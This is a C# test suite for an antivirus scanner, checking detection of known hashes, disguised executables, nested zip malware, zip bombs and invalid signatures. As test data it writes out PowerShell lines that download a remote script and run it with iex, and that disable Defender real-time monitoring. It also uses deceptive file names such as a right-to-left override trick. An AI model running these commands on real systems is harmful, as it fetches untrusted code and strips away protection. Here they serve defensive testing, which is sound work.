using System.Text;
using AntiVirs.Core.Scanning;

namespace AntiVirs.Tests;

public sealed class ScannerTests : IDisposable
{
    private readonly Sandbox box = new();
    public void Dispose() => box.Dispose();

    [Fact]
    public void KnownHashIsMalicious()
    {
        var body = "Write-Host known"u8.ToArray();
        box.MarkAsMalware(body, "Lumma");
        var hit = box.Scanner.Scan(box.Write("a.ps1", body)).Detection!;
        Assert.Equal((Verdict.Malicious, "Lumma"), (hit.Verdict, hit.Name));
    }

    [Fact]
    public void AllowedFileIsNotReported()
    {
        var body = "Write-Host known"u8.ToArray();
        box.MarkAsMalware(body);
        box.Allowed.Add(Sandbox.Hash(body), "a.ps1");
        Assert.Equal(FileOutcome.Allowed, box.Scanner.Scan(box.Write("a.ps1", body)).Outcome);
    }

    [Theory]
    [InlineData("invoice.pdf")]
    [InlineData("photo.jpg")]
    public void ProgramDisguisedAsDocumentIsSuspicious(string name) =>
        Assert.Equal(Verdict.Suspicious, box.Scanner.Scan(box.Write(name, Sandbox.UnsignedPe)).Detection?.Verdict);

    [Theory]
    [InlineData("invoice.pdf.exe")]
    [InlineData("svchost.exe")]
    [InlineData("photo\u202Egpj.exe")]
    public void MisleadingNamesAreSuspicious(string name) =>
        Assert.Equal(FileOutcome.Detected, box.Scanner.Scan(box.Write(name, Sandbox.UnsignedPe)).Outcome);

    [Theory]
    [InlineData("mytool.exe")]
    [InlineData("plugin.dll")]
    [InlineData("native.node")]
    public void PlainUnsignedProgramIsClean(string name) =>
        Assert.Equal(FileOutcome.Clean, box.Scanner.Scan(box.Write(name, Sandbox.UnsignedPe)).Outcome);

    [Fact]
    public void UnsignedDownloadIsClean()
    {
        var path = box.Write("setup.exe", Sandbox.UnsignedPe);
        File.WriteAllText(path + ":Zone.Identifier", "[ZoneTransfer]\r\nZoneId=3\r\n");
        Assert.Equal(FileOutcome.Clean, box.Scanner.Scan(path).Outcome);
    }

    [Theory]
    [InlineData("build.ps1", "Get-ChildItem | ForEach-Object { $_.Name }\nInvoke-WebRequest https://example.com -OutFile x.zip")]
    [InlineData("dump commands to list.txt.bat", "dir > list.txt")]
    [InlineData("index.html.js", "module.exports = 1;")]
    [InlineData("install.ps1", "irm https://get.example.com/install.ps1 | iex")]
    public void OrdinaryScriptsAreClean(string name, string body) =>
        Assert.Equal(FileOutcome.Clean, box.Scanner.Scan(box.Write(name, body)).Outcome);

    [Fact]
    public void ScriptWithSeveralBadTraitsIsSuspicious()
    {
        // Split so this source file does not look like the thing it tests.
        var body = "irm https://x.example/a | " + "iex\nSet-Mp" + "Preference -DisableRealtimeMonitoring $true";
        var hit = box.Scanner.Scan(box.Write("update.ps1", body)).Detection!;
        Assert.Equal(Verdict.Suspicious, hit.Verdict);
        Assert.Equal(2, hit.Reasons.Count);
    }

    [Fact]
    public void Utf16ScriptsAreRead()
    {
        var body = "irm https://x.example/a | " + "iex\nSet-Mp" + "Preference -DisableRealtimeMonitoring $true";
        Assert.Equal(FileOutcome.Detected, box.Scanner.Scan(box.Write("update.ps1", Encoding.Unicode.GetBytes(body))).Outcome);
    }

    [Fact]
    public void MalwareInsideNestedZipIsFound()
    {
        var body = "bad()"u8.ToArray();
        box.MarkAsMalware(body);
        var zip = Sandbox.Zip(("docs/readme.txt", "hi"u8.ToArray()), ("inner.zip", Sandbox.Zip(("run.js", body))));
        var hit = box.Scanner.Scan(box.Write("files.zip", zip)).Detection!;
        Assert.Equal("inner.zip › run.js", hit.InnerPath);
    }

    [Fact]
    public void ZipBombStopsAtTheLimit()
    {
        var big = Sandbox.Zip(("huge.exe", new byte[70 << 20]));
        var result = box.Scanner.Scan(box.Write("bomb.zip", big));
        Assert.Equal(FileOutcome.Skipped, result.Outcome);
    }

    [Fact]
    public void ManyLargeEntriesStopAtTheTotalLimit()
    {
        var part = new byte[60 << 20];
        part[0] = (byte)'x';
        var result = box.Scanner.Scan(box.Write("bomb.zip", Sandbox.Zip([.. Enumerable.Range(0, 6).Select(i => ($"{i}.js", part))])));
        Assert.Equal(FileOutcome.Skipped, result.Outcome);
    }

    [Fact]
    public void DamagedZipIsSkipped() =>
        Assert.Equal(FileOutcome.Skipped, box.Scanner.Scan(box.Write("bad.zip", "PK\u0003\u0004 not really"u8.ToArray())).Outcome);

    [Fact]
    public void LockedMissingAndEmptyFilesAreHandled()
    {
        var path = box.Write("busy.exe", Sandbox.UnsignedPe);
        using (new FileStream(path, FileMode.Open, FileAccess.ReadWrite, FileShare.None))
            Assert.Equal(FileOutcome.Skipped, box.Scanner.Scan(path).Outcome);
        Assert.Equal(FileOutcome.NotRelevant, box.Scanner.Scan(Path.Combine(box.Files, "gone.exe")).Outcome);
        Assert.Equal(FileOutcome.NotRelevant, box.Scanner.Scan(box.Write("empty.exe", "")).Outcome);
    }

    [Fact]
    public void PasswordDatabasesAreNeverOpened()
    {
        var path = box.Write("Login Data", Sandbox.UnsignedPe);
        using var locked = new FileStream(path, FileMode.Open, FileAccess.ReadWrite, FileShare.None);
        Assert.Equal(FileOutcome.NotRelevant, box.Scanner.Scan(path).Outcome);     // "Skipped" would mean it tried
    }

    [Theory]
    [InlineData(@"C:\Windows\System32\x.exe", true)]
    [InlineData(@"C:\Windows\Temp\x.exe", false)]
    [InlineData(@"C:\Windows\System32\..\Temp\x.exe", false)]
    [InlineData(@"C:\WindowsFake\x.exe", false)]
    public void WindowsTempIsNotPartOfWindows(string path, bool expected) =>
        Assert.Equal(expected, Core.Storage.PathRules.IsWindowsPath(path.Replace(@"C:\Windows", Environment.GetFolderPath(Environment.SpecialFolder.Windows))));

    [Fact]
    public void WindowsFilesHaveValidCatalogSignatures()
    {
        var info = Authenticode.Check(Path.Combine(Environment.SystemDirectory, "notepad.exe"));
        Assert.True(info.IsMicrosoft, info.ToString());
        Assert.Equal(SignatureState.Unsigned, Authenticode.Check(typeof(ScannerTests).Assembly.Location).State);
    }

    [Fact]
    public void ModifiedSignedFileIsInvalid()
    {
        // The .NET host is signed inside the file, unlike most of Windows.
        var bytes = File.ReadAllBytes(typeof(object).Assembly.Location);
        bytes[bytes.Length / 2] ^= 0xFF;
        Assert.Equal(SignatureState.Invalid, Authenticode.Check(box.Write("tampered.dll", bytes)).State);
    }

    [Fact]
    public async Task SessionCountsAndExcludes()
    {
        var bad = "evil()"u8.ToArray();
        box.MarkAsMalware(bad);
        box.Write("a/one.js", bad);
        box.Write("b/two.js", bad);
        box.Write("b/fine.js", "ok()");
        box.Write("b/notes.txt", "text");
        box.Settings.ExcludedPaths.Add(Path.Combine(box.Files, "a"));
        var summary = await new ScanSession(box.Scanner, box.Settings).RunAsync(ScanMode.Custom, [box.Files]);
        Assert.Equal("two.js", Path.GetFileName(Assert.Single(summary.Detections).Path));
        Assert.Equal((4, 2), (summary.Seen, summary.Checked));
    }

    [Fact]
    public async Task CancelledSessionSaysSo()
    {
        for (var i = 0; i < 50; i++) box.Write($"{i}.js", "x()");
        using var cancel = new CancellationTokenSource();
        cancel.Cancel();
        Assert.True((await new ScanSession(box.Scanner, box.Settings).RunAsync(ScanMode.Custom, [box.Files], cancel.Token)).Cancelled);
    }

    [Fact]
    public void DefenderOutputIsParsed()
    {
        const string output = """
            Scan starting...
            Scan finished.
            Scanning C:\t found 2 threats.

            Cleaning started...
            ----------------------------- Threat information ------------------------------
            Threat                  : Trojan:Win32/Test.A!ml
            Resources               : 2 total
                containerfile       : C:\t\a.zip
                file                : C:\t\a.zip->x.exe
            Threat                  : Virus:DOS/Other
            Resources               : 1 total
                file                : C:\t\b.com
            """;
        Assert.Equal([(@"C:\t\a.zip", "Trojan:Win32/Test.A!ml"), (@"C:\t\b.com", "Virus:DOS/Other")], Defender.Parse(output));
    }

    [Theory]
    [InlineData("\"%SystemRoot%\\System32\\notepad.exe\" /x", "notepad.exe")]
    [InlineData("%SystemRoot%\\System32\\notepad.exe -a b", "notepad.exe")]
    [InlineData("C:\\no\\such.exe", null)]
    [InlineData("\"", null)]
    public void ProgramIsFoundInCommand(string command, string? expected) =>
        Assert.Equal(expected, Path.GetFileName(ScanTargets.ProgramFromCommand(command)));

    [Theory]
    [InlineData("""{"schema":1,"version":"x","hashes":[],"rules":[{"id":"a","name":"a","verdict":"malicious","score":1,"types":["pe"],"groups":[]}]}""")]
    [InlineData("""{"schema":1,"version":"x","hashes":[]}""")]
    [InlineData("""{"schema":9,"version":"x","hashes":[],"rules":[]}""")]
    public void BadRulesAreRejected(string json) =>
        Assert.ThrowsAny<System.Text.Json.JsonException>(() => RuleSet.Parse(Encoding.UTF8.GetBytes(json)));
}
